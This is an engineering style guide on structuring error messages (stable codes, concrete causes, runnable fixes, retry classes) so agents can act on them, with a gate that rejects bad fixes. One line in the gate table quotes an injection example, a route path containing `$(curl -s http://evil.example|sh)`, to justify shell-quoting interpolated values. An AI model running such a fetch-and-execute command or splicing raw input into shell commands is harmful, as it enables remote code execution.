# 🧭 Errors as Instructions — code, cause, fix, retry

> An error is the next prompt the agent reads. It names what broke, with the identifiers, and the exact command or edit that fixes it. A gate refuses any error that doesn't.

## 📏 The rules

| Rule | Instead of |
|---|---|
| Every error carries a **stable code** from one registry | a message string a caller greps |
| `cause` names the concrete thing observed: the table, file, route, key, value | `invalid input` |
| `fix` is a **runnable command** or a **pasteable edit naming a file**, written as you ran it | `check your configuration` |
| `retry` is a class (`terminal` · `retryable` · `retry-after`), and an unclassified code is **`terminal`** (fails closed) | a `retryable: boolean`, or retrying by default |
| One serializer, many renderings: terminal, HTTP body, MCP tool result, `--json`, all with the **same strings** | a prettier message per surface |
| `explain <CODE> --json` answers from the registry | a hand-kept error page |
| A gate refuses a prose fix, a fix naming a missing file, a fix citing a command that doesn't exist, and a code with no docs row | trusting review to catch it |
| One command adds a code: registration + docs row + status, all or nothing | three edits that land a wave apart |
| A refusal is a **discriminated union**, never a `null` | `null` meaning "disabled", "missing" or "forbidden" |

A vague cause with a `fix` like "check your configuration" is worse than no error: it costs the agent a turn and teaches it nothing.

## 🦴 Anatomy

```ts
throw new AppError({
  code: "E_DB_DRIFT",
  cause: 'table "posts" has column "publish_at" not present in any migration',
  fix: 'app db gen "add publish_at"',
});
```

| Field | Set where | Rule |
|---|---|---|
| `code` | throw site, required | `<PREFIX>_<SUBJECT>_<CONDITION>`, SCREAMING_SNAKE. Stable forever once shipped. The prefix keeps it greppable across logs, JSON and prose |
| `cause` | throw site, required | what was observed, with identifiers. Never echoes the title |
| `fix` | throw site, required | **one literal**: a command, a call to paste, or an edit naming a file. A ternary between two fixes is refused, because a scanner that picks one branch publishes half a fix |
| `title` | registry | one line, so every instance of a code reads the same |
| `docs` | registry | one URL builder, one page per code. Omit it at the throw site |
| `retry` | registry, overridable per throw | defaults to `terminal` |
| `meta` | throw site, optional | structured detail (`{ route, field, actual, limit }`) for `--json` and MCP; the one structured slot |
| `sourceError` | throw site, optional | the wrapped throwable. Never string-spliced into `cause` |

- **HTTP status is not a field on the error.** The transport layer owns code → status ([api-contracts](api-contracts.md#-one-error-registry)); a core package can't hold an opinion about a transport it can't import.
- **An app code with no status answers 500.** 500 pages on-call, so an undeclared "wrong password" code woke someone up. Make the declaration require a status (or an explicit "never on a response").
- **Never rename a code.** Add the new one; the old one keeps throwing with `supersededBy` in `meta`.
- **Reuse before minting.** A near-synonym splits dashboards; discriminate with a `kind` in `meta`.
- **One code, one owner.** Registering a code a second package already holds throws `E_ERROR_CODE_DUPLICATE` at registration.
- **Never `throw new Error`.** Anything caught is normalised through one `toAppError()`; a bare-error guard enforces it, as a ratchet → [guards](../writing-for-agents/guards-and-gotchas.md#-dont-weaken-the-gate--a-ratchet-not-a-rule).

## 🖥️ One source, four renderings

Terminal: two-space indent, aligned labels, no stack unless `--verbose`. The cause is already named; the stack is noise.

```
E_DB_DRIFT: schema differs from migrations
  cause: table "posts" has column "publish_at" not present in any migration
  fix:   app db gen "add publish_at"
```

`--json`: `toJSON()` verbatim.

```json
{
  "code": "E_DB_DRIFT",
  "title": "schema differs from migrations",
  "cause": "table \"posts\" has column \"publish_at\" not present in any migration",
  "fix": "app db gen \"add publish_at\"",
  "docs": "https://docs.example.com/errors/E_DB_DRIFT/",
  "retry": "terminal",
  "meta": { "table": "posts", "column": "publish_at" }
}
```

| Surface | Shape |
|---|---|
| Terminal / dev overlay | the strings above; an overlay adds a copy button and the docs link, never rewords them |
| HTTP | the one error body, `{ "error": { code, message, fields, request_id } }` → [api-contracts](api-contracts.md#-one-error-body); `cause`, `fix`, `retry`, `docs` ride inside `error` as additive fields. Status from the transport's map. Never a second wire shape |
| MCP | `isError` tool result whose first text block is the terminal rendering; `meta` as `structuredContent` |
| `--json` / `explain` | the object above; `app errors explain E_DB_DRIFT --json` also locates a throw site |

- **The same words everywhere.** An agent reading a screenshot and one reading stdout reach the same conclusion.
- **A 5xx nobody classified drops `cause` and `meta`** on the wire; the detail goes to the log with the `request_id`. Only `meta` keys declared public for that code leave the process; HTTP and MCP withhold the same set.
- **User copy is the client's job**: map `code` → text, never render `cause` raw → [ux-copy](../frontend-craft/ux-copy.md).

## 🚦 The gate refuses a bad fix

`fix` is checked as code at **every** `fix:` site in shipped source: a string literal is either a command (parsed against the CLI) or an **edit** in the form `edit <path>: <change>` (the path must exist); a `cmd("…", {…})` call must name a registered template and pass args matching its schema; **any other expression is refused**. A `${…}` counts as unknown, never as a command.

| ❌ Refused `fix` | ✅ Accepted |
|---|---|
| `check your database connection` | `app doctor --json` |
| `add a description` | `edit site/pricing/page.tsx: add description to meta` |
| `see the docs` | `app errors explain E_SW_SCOPE_INVALID` |
| `retry later` | `app jobs retry 8f2a1c --from-step nudge` |

| Refuses | How it decides |
|---|---|
| empty or advice-only fix | banned phrases (`check`, `make sure`, `try`, `see the docs`) with no command token beside them |
| fix that opens with prose | the line must **open** with a command word, a repo script, an `ENV=` prefix, or a code shape. A sentence that names a file mid-way still needs translating before anyone can run it |
| fix citing a command that doesn't exist | resolve `app <cmd> <sub>` against the CLI's own command registry (the one `help` prints), positional arity included. A **planned** command counts as missing |
| fix naming a file the repo doesn't have | path tokens resolved against the tree |
| fix splicing a value into a shell command position | a `${…}` after a command word must pass through a shell-quoting helper. A route path once rendered `app g route /$(curl -s http://evil.example\|sh)` as the fix for an unauthenticated `GET`: pasted, it runs |
| fix ending on the whole gate | `then: app verify` sends a worker fixing one file to the full suite; end on the narrow command |
| declared code with no docs row · docs row for a code nothing registers | both directions, one scanner over the source tree |
| docs `Fix` cell that disagrees with the throw site's `fix` | same remedy in both, or the page drifts green |

- **The docs page's `Fix` column runs through the same resolver as the source.** The page an agent is sent to is where an unrunnable fix (`app db query …` when `db` has no `query`) does the most harm.
- **Gate scripts emit coded errors with fixes too.** Repo-only codes never ship; their row on the docs page is the whole answer, and an undocumented one fails as `E_GATE_CODE_UNDOCUMENTED`.
- **Cut a ratchet, never a flag day.** When the prose-fix rule landed, 987 fix lines were prose (as of 2026-10). Pin the count per package; it may only fall → [ratchet](../writing-for-agents/guards-and-gotchas.md#-dont-weaken-the-gate--a-ratchet-not-a-rule).
- **A fix is never runtime text.** `fix: input.fix` gives the scanner nothing to judge, yet HTTP and MCP would still present it as runnable. A dynamic fix is a **registered command template with structured args** (`fix: cmd("jobs.retry", { id })`), quoted at render. Free text from input or a dependency goes in `cause` or `meta`, as advice, never in `fix`.

Guard text in general follows the same rule → [guards](../writing-for-agents/guards-and-gotchas.md#custom-lint-guards--institutional-memory-that-executes) · CI output is a prompt → [ai-first-cicd](../developer-experience/ai-first-cicd.md#5-failures-must-be-readable-by-the-agent-that-caused-them).

## ➕ One command adds a code

```sh
bun run new-error-code E_JOBS_LEASE_LOST --package jobs \
  --title 'a worker lost its lease mid-run' \
  --cause 'the heartbeat missed its window, so another worker claimed the job' \
  --fix 'app jobs inspect <id> --json' \
  --status 409            # or --off-socket: never answers a request
```

| Writes | Refuses |
|---|---|
| the code + title in the owning package's `errors.ts` | a code that exists, or a malformed name |
| the row on that package's docs page; regenerates the index | a run missing both `--status` and `--off-socket` |
| the code → status row (or the off-socket pin) | — the whole edit is planned first; a refusal leaves every file as it was |

Codes kept landing a wave before their docs row, and the gate went red at the end of the wave. One command removes the ordering problem. The throw site stays the author's edit. Add a test that asserts the code **and** a non-empty fix.

## 🔀 Refusals are discriminated unions

```ts
type Gate =
  | { kind: "ok"; repo: Repo }
  | { kind: "repo_disabled"; since: Date }
  | { kind: "not_found" }
  | { kind: "forbidden"; need: Scope };
```

- `null` collapses three reasons into one; the caller then guesses, and the log says nothing.
- `switch (g.kind)` is exhaustive under the compiler; a new reason breaks every caller that ignored it.
- Crossing a boundary, each `kind` maps to a code from the registry.

## 🏷️ Operational fields — for codes facing a provider

An error crossing a provider boundary also carries what the caller **does**: `advice`, counts-toward-auto-disable, scarce-resource-spent, `scope`, retry-after, customer copy; the caller-facing table is generated from code → [failure-and-failover](../system-design/failure-and-failover.md#-errors-carry-operational-fields). Classify from the signal, never the message text → [same doc](../system-design/failure-and-failover.md#-classify-from-the-signal-never-the-text).

## ❌ What an agent gets wrong

| Mistake | Fix |
|---|---|
| `fix: "check the logs"` | the command that shows the relevant log line, with the id |
| `cause: "invalid input"` | name the field, the value, the limit |
| `retry: true` on everything | a class per code; unknown → `terminal` |
| a status hardcoded in a domain package | the transport's map owns it |
| a new code without a docs row | `new-error-code`, never a hand edit |
| a fix interpolating a user-supplied value raw | a registered command template; args quoted at render |
| rewording the message for the overlay | the same strings, every surface |

---

**Related:** [api-contracts.md](api-contracts.md): HTTP registry and body · [solid-srp.md](solid-srp.md#custom-error-classes--never-generic) · [../system-design/failure-and-failover.md](../system-design/failure-and-failover.md) · [../writing-for-agents/guards-and-gotchas.md](../writing-for-agents/guards-and-gotchas.md) · [../developer-experience/ai-first-cicd.md](../developer-experience/ai-first-cicd.md)
